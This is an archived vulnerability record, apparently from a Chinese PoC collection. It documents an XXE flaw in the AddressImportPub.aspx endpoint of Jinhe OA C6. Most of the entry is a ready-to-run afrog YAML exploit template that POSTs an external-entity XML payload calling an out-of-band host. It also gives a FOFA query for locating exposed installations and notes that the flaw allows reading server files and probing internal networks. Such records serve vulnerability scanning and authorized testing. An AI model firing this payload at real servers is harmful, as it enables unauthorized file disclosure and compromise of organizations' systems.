---
title: 'jinhe-oa-addressimportpub-xxe: 金和OA AddressImportPub.aspx XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinheoa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-addressimportpub-xxe.yaml
biupoc_url: https://poc.biu.life/ti/lKu1UV7fTgkFtOlPk5dFpnGr4k9z8PLm9S1NkhbD7VEsUle7cYITHbPCv6bs1tM_dzrucLCov00j2FUG8BufkBOLyJMhopeQ9c5Cnz33XipyM3VDtuuRHN0
references:
- https://mrxn.net/jswz/jhsoft-AddressImportPub-xxe.html
- https://mrxn.net/jswz/jhsoft-AddressImportPub-xxe-2.html
- https://www.ddpoc.com/DVB-2025-10239.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.oscs1024.com/hd/MPS-qouf-r0dw
- https://cn-sec.com/archives/tag/xxe%E6%BC%8F%E6%B4%9E/page/5
---

# jinhe-oa-addressimportpub-xxe: 金和OA AddressImportPub.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lKu1UV7fTgkFtOlPk5dFpnGr4k9z8PLm9S1NkhbD7VEsUle7cYITHbPCv6bs1tM_dzrucLCov00j2FUG8BufkBOLyJMhopeQ9c5Cnz33XipyM3VDtuuRHN0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinheoa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。金和OA C6 AddressImportPub.aspx 接口处存在XXE漏洞，未授权的攻击者可以通过此漏洞读取服务器上敏感文件或探测内网服务信息，进一步利用可导致服务器失陷fofa: app="金和网络-金和OA"

## PoC

```yaml
id: jinhe-oa-addressimportpub-xxe

info:
  name: 金和OA AddressImportPub.aspx XXE漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。金和OA C6 AddressImportPub.aspx 接口处存在XXE漏洞，未授权的攻击者可以通过此漏洞读取服务器上敏感文件或探测内网服务信息，进一步利用可导致服务器失陷
    fofa: app="金和网络-金和OA"
  reference:
    - https://mrxn.net/jswz/jhsoft-AddressImportPub-xxe.html
  tags: jinhe,oa,xxe
  created: 2025/09/11

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.addressbook/AddressImportPub.aspx/
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
        <!ENTITY % remote SYSTEM "{{oobHTTP}}/xxe_test">
        %remote;]>
        <root/>
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_jinhe-oa-addressimportpub-xxe-金和oa-addressimportpub-aspx-xxe漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-addressimportpub-xxe-金和oa-addressimportpub-aspx-xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-addressimportpub-xxe.yaml
- https://mrxn.net/jswz/jhsoft-AddressImportPub-xxe.html
- https://mrxn.net/jswz/jhsoft-AddressImportPub-xxe-2.html
- https://www.ddpoc.com/DVB-2025-10239.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.oscs1024.com/hd/MPS-qouf-r0dw
- https://cn-sec.com/archives/tag/xxe%E6%BC%8F%E6%B4%9E/page/5
